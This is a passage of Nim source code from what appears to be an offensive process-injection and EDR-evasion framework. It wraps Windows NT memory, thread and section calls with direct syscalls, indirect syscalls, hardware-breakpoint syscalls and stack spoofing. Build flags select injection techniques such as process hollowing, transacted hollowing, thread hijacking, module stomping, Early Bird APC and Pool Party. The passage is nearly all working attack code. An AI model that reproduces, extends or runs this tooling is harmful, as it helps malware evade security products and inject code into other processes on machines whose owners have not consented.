                     cast[pointer](BaseAddress),
                     cast[pointer](ZeroBits),
                     cast[pointer](RegionSize),
                     cast[pointer](AllocationType),
                     cast[pointer](Protect))
    else:
      # Fallback to Windows API
      let allocAddr = VirtualAlloc(nil, RegionSize[], AllocationType, Protect)
      if allocAddr == nil:
        return 0xC0000017'i32
      BaseAddress[] = allocAddr
      return 0

  proc NtProtectVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: ptr PVOID,
      RegionSize: ptr SIZE_T,
      NewProtect: ULONG,
      OldProtect: ptr ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtProtectVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtProtectVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtProtectVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       cast[pointer](BaseAddress),
                       cast[pointer](RegionSize),
                       cast[pointer](NewProtect),
                       cast[pointer](OldProtect))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ProcessHandle),
        cast[uint64](BaseAddress),
        cast[uint64](RegionSize),
        cast[uint64](NewProtect),
        cast[uint64](OldProtect)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      RegionSize,
                      NewProtect,
                      OldProtect)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ProcessHandle),
                     cast[pointer](BaseAddress),
                     cast[pointer](RegionSize),
                     cast[pointer](NewProtect),
                     cast[pointer](OldProtect))
    else:
      # Fallback to Windows API
      let success = VirtualProtect(BaseAddress[], RegionSize[], NewProtect, OldProtect)
      if success == 0:
        return 0xC0000045'i32
      return 0

  proc NtWriteVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: PVOID,
      Buffer: PVOID,
      NumberOfBytesToWrite: SIZE_T,
      NumberOfBytesWritten: ptr SIZE_T
  ): NTSTATUS =
    if not syscallTable.hasKey("NtWriteVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtWriteVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtWriteVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       BaseAddress,
                       Buffer,
                       cast[pointer](NumberOfBytesToWrite),
                       cast[pointer](NumberOfBytesWritten))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      Buffer,
                      NumberOfBytesToWrite,
                      NumberOfBytesWritten)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ProcessHandle),
                     BaseAddress,
                     Buffer,
                     cast[pointer](NumberOfBytesToWrite),
                     cast[pointer](NumberOfBytesWritten))
    else:
      # Fallback to Windows API
      let success = WriteProcessMemory(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToWrite, NumberOfBytesWritten)
      if success == 0:
        return 0xC0000045'i32
      return 0

  proc NtCreateThreadEx(
      ThreadHandle: ptr HANDLE,
      DesiredAccess: ACCESS_MASK,
      ObjectAttributes: PVOID,
      ProcessHandle: HANDLE,
      StartRoutine: PVOID,
      Argument: PVOID,
      CreateFlags: ULONG,
      ZeroBits: SIZE_T,
      StackSize: SIZE_T,
      MaximumStackSize: SIZE_T,
      AttributeList: PVOID
  ): NTSTATUS =
    if not syscallTable.hasKey("NtCreateThreadEx"):
      return 0xC0000001'i32

    let info = syscallTable["NtCreateThreadEx"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall11(info.ssn, hwbpGetFuncAddr("NtCreateThreadEx"),
                        ThreadHandle,
                        cast[pointer](DesiredAccess),
                        ObjectAttributes,
                        cast[pointer](ProcessHandle),
                        StartRoutine,
                        Argument,
                        cast[pointer](CreateFlags),
                        cast[pointer](ZeroBits),
                        cast[pointer](StackSize),
                        cast[pointer](MaximumStackSize),
                        AttributeList)
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      DesiredAccess,
                      ObjectAttributes,
                      ProcessHandle,
                      StartRoutine,
                      Argument,
                      CreateFlags,
                      ZeroBits,
                      StackSize,
                      MaximumStackSize,
                      AttributeList)
    elif USE_DIRECT_SYSCALLS:
      return syscall11(info.ssn,
                      ThreadHandle,
                      cast[pointer](DesiredAccess),
                      ObjectAttributes,
                      cast[pointer](ProcessHandle),
                      StartRoutine,
                      Argument,
                      cast[pointer](CreateFlags),
                      cast[pointer](ZeroBits),
                      cast[pointer](StackSize),
                      cast[pointer](MaximumStackSize),
                      AttributeList)
    else:
      # Fallback to Windows API
      let hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](StartRoutine), Argument, 0, nil)
      if hThread == 0:
        return 0xC00000BB'i32
      ThreadHandle[] = hThread
      return 0

  proc NtQueueApcThread(
      ThreadHandle: HANDLE,
      ApcRoutine: PVOID,
      ApcArgument1: PVOID,
      ApcArgument2: PVOID,
      ApcArgument3: PVOID
  ): NTSTATUS =
    if not syscallTable.hasKey("NtQueueApcThread"):
      return 0xC0000001'i32

    let info = syscallTable["NtQueueApcThread"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueueApcThread"),
                       cast[pointer](ThreadHandle),
                       ApcRoutine,
                       ApcArgument1,
                       ApcArgument2,
                       ApcArgument3)
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ThreadHandle),
        cast[uint64](ApcRoutine),
        cast[uint64](ApcArgument1),
        cast[uint64](ApcArgument2),
        cast[uint64](ApcArgument3)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      ApcRoutine,
                      ApcArgument1,
                      ApcArgument2,
                      ApcArgument3)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ThreadHandle),
                     ApcRoutine,
                     ApcArgument1,
                     ApcArgument2,
                     ApcArgument3)
    else:
      # Fallback to Windows API
      return 0xC0000001'i32  # No direct Windows API equivalent

  proc NtSetInformationThread(
      ThreadHandle: HANDLE,
      ThreadInformationClass: ULONG,
      ThreadInformation: PVOID,
      ThreadInformationLength: ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtSetInformationThread"):
      return 0xC0000001'i32

    let info = syscallTable["NtSetInformationThread"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtSetInformationThread"),
                       cast[pointer](ThreadHandle),
                       cast[pointer](ThreadInformationClass),
                       ThreadInformation,
                       cast[pointer](ThreadInformationLength))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ThreadHandle),
        cast[uint64](ThreadInformationClass),
        cast[uint64](ThreadInformation),
        cast[uint64](ThreadInformationLength)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      ThreadInformationClass,
                      ThreadInformation,
                      ThreadInformationLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall4(info.ssn,
                     cast[pointer](ThreadHandle),
                     cast[pointer](ThreadInformationClass),
                     ThreadInformation,
                     cast[pointer](ThreadInformationLength))
    else:
      # Fallback: dynamically resolve from ntdll
      type NtSetInformationThreadProc = proc(ThreadHandle: HANDLE, ThreadInformationClass: ULONG, ThreadInformation: PVOID, ThreadInformationLength: ULONG): NTSTATUS {.stdcall.}
      let hNtdll = GetModuleHandleA("ntdll.dll")
      let pFunc = GetProcAddress(hNtdll, "NtSetInformationThread")
      if pFunc == nil:
        return 0xC0000001'i32
      return cast[NtSetInformationThreadProc](pFunc)(ThreadHandle, ThreadInformationClass, ThreadInformation, ThreadInformationLength)

  proc NtQueryInformationThread(
      ThreadHandle: HANDLE,
      ThreadInformationClass: ULONG,
      ThreadInformation: PVOID,
      ThreadInformationLength: ULONG,
      ReturnLength: ptr ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtQueryInformationThread"):
      return 0xC0000001'i32

    let info = syscallTable["NtQueryInformationThread"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueryInformationThread"),
                       cast[pointer](ThreadHandle),
                       cast[pointer](ThreadInformationClass),
                       ThreadInformation,
                       cast[pointer](ThreadInformationLength),
                       cast[pointer](ReturnLength))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ThreadHandle),
        cast[uint64](ThreadInformationClass),
        cast[uint64](ThreadInformation),
        cast[uint64](ThreadInformationLength),
        cast[uint64](ReturnLength)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      ThreadInformationClass,
                      ThreadInformation,
                      ThreadInformationLength,
                      ReturnLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ThreadHandle),
                     cast[pointer](ThreadInformationClass),
                     ThreadInformation,
                     cast[pointer](ThreadInformationLength),
                     cast[pointer](ReturnLength))
    else:
      # Fallback: dynamically resolve from ntdll
      type NtQueryInformationThreadProc = proc(ThreadHandle: HANDLE, ThreadInformationClass: ULONG, ThreadInformation: PVOID, ThreadInformationLength: ULONG, ReturnLength: ptr ULONG): NTSTATUS {.stdcall.}
      let hNtdll = GetModuleHandleA("ntdll.dll")
      let pFunc = GetProcAddress(hNtdll, "NtQueryInformationThread")
      if pFunc == nil:
        return 0xC0000001'i32
      return cast[NtQueryInformationThreadProc](pFunc)(ThreadHandle, ThreadInformationClass, ThreadInformation, ThreadInformationLength, ReturnLength)

  proc NtOpenProcess(
      ProcessHandle: ptr HANDLE,
      DesiredAccess: ACCESS_MASK,
      ObjectAttributes: ptr OBJECT_ATTRIBUTES,
      ClientId: ptr CLIENT_ID
  ): NTSTATUS =
    if not syscallTable.hasKey("NtOpenProcess"):
      return 0xC0000001'i32

    let info = syscallTable["NtOpenProcess"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtOpenProcess"),
                       ProcessHandle,
                       cast[pointer](DesiredAccess),
                       ObjectAttributes,
                       ClientId)
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      DesiredAccess,
                      ObjectAttributes,
                      ClientId)
    elif USE_DIRECT_SYSCALLS:
      return syscall4(info.ssn,
                     ProcessHandle,
                     cast[pointer](DesiredAccess),
                     ObjectAttributes,
                     ClientId)
    else:
      # Fallback to Windows API
      let hProcess = OpenProcess(DesiredAccess, FALSE, cast[DWORD](ClientId.UniqueProcess))
      if hProcess == 0:
        return 0xC0000022'i32  # STATUS_ACCESS_DENIED
      ProcessHandle[] = hProcess
      return 0

  proc NtReadVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: PVOID,
      Buffer: PVOID,
      NumberOfBytesToRead: SIZE_T,
      NumberOfBytesRead: ptr SIZE_T
  ): NTSTATUS =
    if not syscallTable.hasKey("NtReadVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtReadVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtReadVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       BaseAddress,
                       Buffer,
                       cast[pointer](NumberOfBytesToRead),
                       cast[pointer](NumberOfBytesRead))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      Buffer,
                      NumberOfBytesToRead,
                      NumberOfBytesRead)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ProcessHandle),
                     BaseAddress,
                     Buffer,
                     cast[pointer](NumberOfBytesToRead),
                     cast[pointer](NumberOfBytesRead))
    else:
      # Fallback to Windows API
      if ReadProcessMemory(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToRead, NumberOfBytesRead) != 0:
        return 0  # STATUS_SUCCESS
      else:
        return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

  proc NtQueryVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: PVOID,
      MemoryInformationClass: DWORD,  # MemoryBasicInformation = 0
      MemoryInformation: PVOID,       # ptr MEMORY_BASIC_INFORMATION
      MemoryInformationLength: SIZE_T,
      ReturnLength: ptr SIZE_T
  ): NTSTATUS =
    if not syscallTable.hasKey("NtQueryVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtQueryVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall6(info.ssn, hwbpGetFuncAddr("NtQueryVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       BaseAddress,
                       cast[pointer](MemoryInformationClass),
                       MemoryInformation,
                       cast[pointer](MemoryInformationLength),
                       ReturnLength)
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      MemoryInformationClass,
                      MemoryInformation,
                      MemoryInformationLength,
                      ReturnLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall6(info.ssn,
                     cast[pointer](ProcessHandle),
                     BaseAddress,
                     cast[pointer](MemoryInformationClass),
                     MemoryInformation,
                     cast[pointer](MemoryInformationLength),
                     ReturnLength)
    else:
      # Fallback to Windows API VirtualQueryEx
      let size = VirtualQueryEx(ProcessHandle, BaseAddress,
                                cast[ptr MEMORY_BASIC_INFORMATION](MemoryInformation),
                                MemoryInformationLength)
      if size == 0:
        return 0xC0000001'i32  # STATUS_UNSUCCESSFUL
      if ReturnLength != nil:
        ReturnLength[] = size
      return 0  # STATUS_SUCCESS

  when USE_THREAD_HIJACK or USE_PROCESS_HOLLOWING:
    # Syscalls shared by WTH and Process Hollowing
    proc NtOpenThread(
        ThreadHandle: ptr HANDLE,
        DesiredAccess: ACCESS_MASK,
        ObjectAttributes: ptr OBJECT_ATTRIBUTES,
        ClientId: ptr CLIENT_ID
    ): NTSTATUS =
      if not syscallTable.hasKey("NtOpenThread"):
        return 0xC0000001'i32

      let info = syscallTable["NtOpenThread"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtOpenThread"),
                         ThreadHandle,
                         cast[pointer](DesiredAccess),
                         ObjectAttributes,
                         ClientId)
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ThreadHandle,
                        DesiredAccess,
                        ObjectAttributes,
                        ClientId)
      elif USE_DIRECT_SYSCALLS:
        return syscall4(info.ssn,
                       ThreadHandle,
                       cast[pointer](DesiredAccess),
                       ObjectAttributes,
                       ClientId)
      else:
        # Fallback to Windows API
        let hThread = OpenThread(DesiredAccess, FALSE, cast[DWORD](ClientId.UniqueThread))
        if hThread == 0:
          return 0xC0000022'i32  # STATUS_ACCESS_DENIED
        ThreadHandle[] = hThread
        return 0

    proc NtQuerySystemInformation(
        SystemInformationClass: SYSTEM_INFORMATION_CLASS,
        SystemInformation: PVOID,
        SystemInformationLength: ULONG,
        ReturnLength: ptr ULONG
    ): NTSTATUS =
      if not syscallTable.hasKey("NtQuerySystemInformation"):
        return 0xC0000001'i32

      let info = syscallTable["NtQuerySystemInformation"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtQuerySystemInformation"),
                         cast[pointer](SystemInformationClass),
                         SystemInformation,
                         cast[pointer](SystemInformationLength),
                         cast[pointer](ReturnLength))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        SystemInformationClass,
                        SystemInformation,
                        SystemInformationLength,
                        ReturnLength)
      elif USE_DIRECT_SYSCALLS:
        return syscall4(info.ssn,
                       cast[pointer](SystemInformationClass),
                       SystemInformation,
                       cast[pointer](SystemInformationLength),
                       cast[pointer](ReturnLength))
      else:
        # Fallback to dynamic loading from ntdll.dll
        let hNtdll = GetModuleHandleA("ntdll.dll")
        if hNtdll == 0:
          return 0xC0000001'i32

        type NtQuerySystemInformationProc = proc(
          SystemInformationClass: SYSTEM_INFORMATION_CLASS,
          SystemInformation: PVOID,
          SystemInformationLength: ULONG,
          ReturnLength: ptr ULONG
        ): NTSTATUS {.stdcall.}

        let pNtQuerySystemInformation = cast[NtQuerySystemInformationProc](
          GetProcAddress(hNtdll, "NtQuerySystemInformation")
        )

        if pNtQuerySystemInformation == nil:
          return 0xC0000001'i32

        return pNtQuerySystemInformation(
          SystemInformationClass,
          SystemInformation,
          SystemInformationLength,
          ReturnLength
        )

    proc NtGetContextThread(
        ThreadHandle: HANDLE,
        Context: ptr CONTEXT
    ): NTSTATUS =
      if not syscallTable.hasKey("NtGetContextThread"):
        return 0xC0000001'i32

      let info = syscallTable["NtGetContextThread"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall2(info.ssn, hwbpGetFuncAddr("NtGetContextThread"),
                         cast[pointer](ThreadHandle),
                         cast[pointer](Context))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ThreadHandle,
                        Context)
      elif USE_DIRECT_SYSCALLS:
        return syscall2(info.ssn,
                       cast[pointer](ThreadHandle),
                       cast[pointer](Context))
      else:
        # Fallback to Windows API
        if GetThreadContext(ThreadHandle, Context) != 0:
          return 0  # STATUS_SUCCESS
        else:
          return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

  when USE_PROCESS_HOLLOWING or USE_TRANSACTED_HOLLOWING:
    # Process Hollowing + Transacted Hollowing syscalls

    proc NtQueryInformationProcess(
        ProcessHandle: HANDLE,
        ProcessInformationClass: ULONG,
        ProcessInformation: PVOID,
        ProcessInformationLength: ULONG,
        ReturnLength: PULONG
    ): NTSTATUS =
      if not syscallTable.hasKey("NtQueryInformationProcess"):
        return 0xC0000001'i32

      let info = syscallTable["NtQueryInformationProcess"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueryInformationProcess"),
                         cast[pointer](ProcessHandle),
                         cast[pointer](ProcessInformationClass),
                         ProcessInformation,
                         cast[pointer](ProcessInformationLength),
                         cast[pointer](ReturnLength))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ProcessHandle,
                        ProcessInformationClass,
                        ProcessInformation,
                        ProcessInformationLength,
                        ReturnLength)
      elif USE_DIRECT_SYSCALLS:
        return syscall5(info.ssn,
                       cast[pointer](ProcessHandle),
                       cast[pointer](ProcessInformationClass),
                       ProcessInformation,
                       cast[pointer](ProcessInformationLength),
                       cast[pointer](ReturnLength))
      else:
        # No WinAPI fallback
        return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

    proc NtUnmapViewOfSection(
        ProcessHandle: HANDLE,
        BaseAddress: PVOID
    ): NTSTATUS =
      if not syscallTable.hasKey("NtUnmapViewOfSection"):
        return 0xC0000001'i32

      let info = syscallTable["NtUnmapViewOfSection"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall2(info.ssn, hwbpGetFuncAddr("NtUnmapViewOfSection"),
                         cast[pointer](ProcessHandle),
                         BaseAddress)
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ProcessHandle,
                        BaseAddress)
      elif USE_DIRECT_SYSCALLS:
        return syscall2(info.ssn,
                       cast[pointer](ProcessHandle),
                       cast[pointer](BaseAddress))
      else:
        # No WinAPI fallback for NtUnmapViewOfSection - must use syscall
        return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

    proc NtSetContextThread(
        ThreadHandle: HANDLE,
        Context: ptr CONTEXT
    ): NTSTATUS =
      if not syscallTable.hasKey("NtSetContextThread"):
        return 0xC0000001'i32

      let info = syscallTable["NtSetContextThread"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall2(info.ssn, hwbpGetFuncAddr("NtSetContextThread"),
                         cast[pointer](ThreadHandle),
                         cast[pointer](Context))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ThreadHandle,
                        Context)
      elif USE_DIRECT_SYSCALLS:
        return syscall2(info.ssn,
                       cast[pointer](ThreadHandle),
                       cast[pointer](Context))
      else:
        # Fallback to Windows API
        if SetThreadContext(ThreadHandle, Context) != 0:
          return 0  # STATUS_SUCCESS
        else:
          return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

  when USE_PROCESS_HOLLOWING or USE_EARLY_CASCADE or USE_TRANSACTED_HOLLOWING or USE_THREAD_NAME_CALLING or USE_EARLY_BIRD:
    # NtResumeThread - needed by Process Hollowing, Early Cascade, Transacted Hollowing,
    # Thread Name-Calling, and Early Bird APC
    proc NtResumeThread(
        ThreadHandle: HANDLE,
        SuspendCount: ptr ULONG
    ): NTSTATUS =
      if not syscallTable.hasKey("NtResumeThread"):
        return 0xC0000001'i32

      let info = syscallTable["NtResumeThread"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall2(info.ssn, hwbpGetFuncAddr("NtResumeThread"),
                         cast[pointer](ThreadHandle),
                         cast[pointer](SuspendCount))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        ThreadHandle,
                        SuspendCount)
      elif USE_DIRECT_SYSCALLS:
        return syscall2(info.ssn,
                       cast[pointer](ThreadHandle),
                       cast[pointer](SuspendCount))
      else:
        # Fallback to Windows API
        let result = ResumeThread(ThreadHandle)
        if result != cast[DWORD](-1):
          if SuspendCount != nil:
            SuspendCount[] = result
          return 0  # STATUS_SUCCESS
        else:
          return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

  when USE_MODULE_STOMPING or USE_TRANSACTED_HOLLOWING:
    # Section mapping syscalls (Module Stomping + Transacted Hollowing)

    const
      SEC_IMAGE = 0x1000000'u32
      SEC_COMMIT = 0x8000000'u32
      SECTION_ALL_ACCESS = 0x000F001F'u32

    type
      SECTION_INHERIT = enum
        ViewShare = 1
        ViewUnmap = 2

    proc NtCreateSection(
        SectionHandle: ptr HANDLE,
        DesiredAccess: ULONG,
        ObjectAttributes: PVOID,
        MaximumSize: ptr LARGE_INTEGER,
        SectionPageProtection: ULONG,
        AllocationAttributes: ULONG,
        FileHandle: HANDLE
    ): NTSTATUS =
      if not syscallTable.hasKey("NtCreateSection"):
        return 0xC0000001'i32

      let info = syscallTable["NtCreateSection"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall7(info.ssn, hwbpGetFuncAddr("NtCreateSection"),
                         cast[pointer](SectionHandle),
                         cast[pointer](DesiredAccess),
                         ObjectAttributes,
                         cast[pointer](MaximumSize),
                         cast[pointer](SectionPageProtection),
                         cast[pointer](AllocationAttributes),
                         cast[pointer](FileHandle))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        SectionHandle,
                        DesiredAccess,
                        ObjectAttributes,
                        MaximumSize,
                        SectionPageProtection,
                        AllocationAttributes,
                        FileHandle)
      elif USE_DIRECT_SYSCALLS:
        return syscall7(info.ssn,
                       cast[pointer](SectionHandle),
                       cast[pointer](DesiredAccess),
                       ObjectAttributes,
                       cast[pointer](MaximumSize),
                       cast[pointer](SectionPageProtection),
                       cast[pointer](AllocationAttributes),
                       cast[pointer](FileHandle))
      else:
        # Fallback to WinAPI - CreateFileMappingW
        var hSection = CreateFileMappingW(
          FileHandle,
          nil,
          SectionPageProtection,
          0,
          0,
          nil
        )
        if hSection != 0 and hSection != INVALID_HANDLE_VALUE:
          SectionHandle[] = hSection
          return 0  # STATUS_SUCCESS
        else:
          return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

    proc NtMapViewOfSection(
        SectionHandle: HANDLE,
        ProcessHandle: HANDLE,
        BaseAddress: ptr PVOID,
        ZeroBits: ULONG,
        CommitSize: SIZE_T,
        SectionOffset: ptr LARGE_INTEGER,
        ViewSize: ptr SIZE_T,
        InheritDisposition: SECTION_INHERIT,
        AllocationType: ULONG,
        Win32Protect: ULONG
    ): NTSTATUS =
      if not syscallTable.hasKey("NtMapViewOfSection"):
        return 0xC0000001'i32

      let info = syscallTable["NtMapViewOfSection"]

      when USE_HWBP_SYSCALLS:
        return hwbpCall10(info.ssn, hwbpGetFuncAddr("NtMapViewOfSection"),
                          cast[pointer](SectionHandle),
                          cast[pointer](ProcessHandle),
                          cast[pointer](BaseAddress),
                          cast[pointer](ZeroBits),
                          cast[pointer](CommitSize),
                          cast[pointer](SectionOffset),
                          cast[pointer](ViewSize),
                          cast[pointer](ord(InheritDisposition)),
                          cast[pointer](AllocationType),
                          cast[pointer](Win32Protect))
      elif USE_INDIRECT_SYSCALLS:
        return doSyscall(info.ssn, info.address,
                        SectionHandle,
                        ProcessHandle,
                        BaseAddress,
                        ZeroBits,
                        CommitSize,
                        SectionOffset,
                        ViewSize,
                        InheritDisposition,
                        AllocationType,
                        Win32Protect)
      elif USE_DIRECT_SYSCALLS:
        return syscall10(info.ssn,
                        cast[pointer](SectionHandle),
                        cast[pointer](ProcessHandle),
                        cast[pointer](BaseAddress),
                        cast[pointer](ZeroBits),
                        cast[pointer](CommitSize),
                        cast[pointer](SectionOffset),
                        cast[pointer](ViewSize),
                        cast[pointer](ord(InheritDisposition)),
                        cast[pointer](AllocationType),
                        cast[pointer](Win32Protect))
      else:
        # Fallback to WinAPI - MapViewOfFile
        var mappedAddr = MapViewOfFile(
          SectionHandle,
          FILE_MAP_ALL_ACCESS or FILE_MAP_EXECUTE,
          0,
          0,
          0
        )
        if mappedAddr != nil:
          BaseAddress[] = mappedAddr
          return 0  # STATUS_SUCCESS
        else:
          return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

#═══════════════════════════════════════════════════════════════
# POOL PARTY TP_WAIT SYSCALLS (outside syscall block - always available)
#═══════════════════════════════════════════════════════════════

when USE_POOL_PARTY_WAIT:
  proc NtQueryObject(
      Handle: HANDLE,
      ObjectInformationClass: ULONG,
      ObjectInformation: PVOID,
      ObjectInformationLength: ULONG,
      ReturnLength: PULONG
  ): NTSTATUS =
    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      if not syscallTable.hasKey("NtQueryObject"):
        return 0xC0000001'i32
      let info = syscallTable["NtQueryObject"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueryObject"),
                       cast[pointer](Handle),
                       cast[pointer](ObjectInformationClass),
                       ObjectInformation,
                       cast[pointer](ObjectInformationLength),
                       cast[pointer](ReturnLength))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      Handle,
                      ObjectInformationClass,
                      ObjectInformation,
                      ObjectInformationLength,
                      ReturnLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](Handle),
                     cast[pointer](ObjectInformationClass),
                     ObjectInformation,
                     cast[pointer](ObjectInformationLength),
                     cast[pointer](ReturnLength))
    else:
      # Fallback to WinAPI using GetProcAddress
      type NtQueryObjectProc = proc(Handle: HANDLE, ObjectInformationClass: ULONG, ObjectInformation: PVOID, ObjectInformationLength: ULONG, ReturnLength: PULONG): NTSTATUS {.stdcall.}
      let pNtQueryObject = cast[NtQueryObjectProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtQueryObject"))
      if pNtQueryObject == nil:
        return 0xC0000001'i32
      return pNtQueryObject(Handle, ObjectInformationClass, ObjectInformation, ObjectInformationLength, ReturnLength)

  proc NtDuplicateObject(
      SourceProcessHandle: HANDLE,
      SourceHandle: HANDLE,
      TargetProcessHandle: HANDLE,
      TargetHandle: ptr HANDLE,
      DesiredAccess: ACCESS_MASK,
      HandleAttributes: ULONG,
      Options: ULONG
  ): NTSTATUS =
    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      if not syscallTable.hasKey("NtDuplicateObject"):
        return 0xC0000001'i32
      let info = syscallTable["NtDuplicateObject"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall7(info.ssn, hwbpGetFuncAddr("NtDuplicateObject"),
                       cast[pointer](SourceProcessHandle),
                       cast[pointer](SourceHandle),
                       cast[pointer](TargetProcessHandle),
                       cast[pointer](TargetHandle),
                       cast[pointer](DesiredAccess),
                       cast[pointer](HandleAttributes),
                       cast[pointer](Options))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      SourceProcessHandle,
                      SourceHandle,
                      TargetProcessHandle,
                      TargetHandle,
                      DesiredAccess,
                      HandleAttributes,
                      Options)
    elif USE_DIRECT_SYSCALLS:
      return syscall7(info.ssn,
                     cast[pointer](SourceProcessHandle),
                     cast[pointer](SourceHandle),
                     cast[pointer](TargetProcessHandle),
                     cast[pointer](TargetHandle),
                     cast[pointer](DesiredAccess),
                     cast[pointer](HandleAttributes),
                     cast[pointer](Options))
    else:
      # Fallback to WinAPI DuplicateHandle
      if DuplicateHandle(SourceProcessHandle, SourceHandle, TargetProcessHandle, TargetHandle, DesiredAccess, HandleAttributes.WINBOOL, Options) != 0:
        return 0  # STATUS_SUCCESS
      else:
        return 0xC0000001'i32  # STATUS_UNSUCCESSFUL

  proc NtAssociateWaitCompletionPacket(
      WaitCompletionPacketHandle: HANDLE,
      IoCompletionHandle: HANDLE,
      TargetObjectHandle: HANDLE,
      KeyContext: PVOID,
      ApcContext: PVOID,
      IoStatus: NTSTATUS,
      IoStatusInformation: ULONG_PTR,
      AlreadySignaled: PBOOLEAN
  ): NTSTATUS =
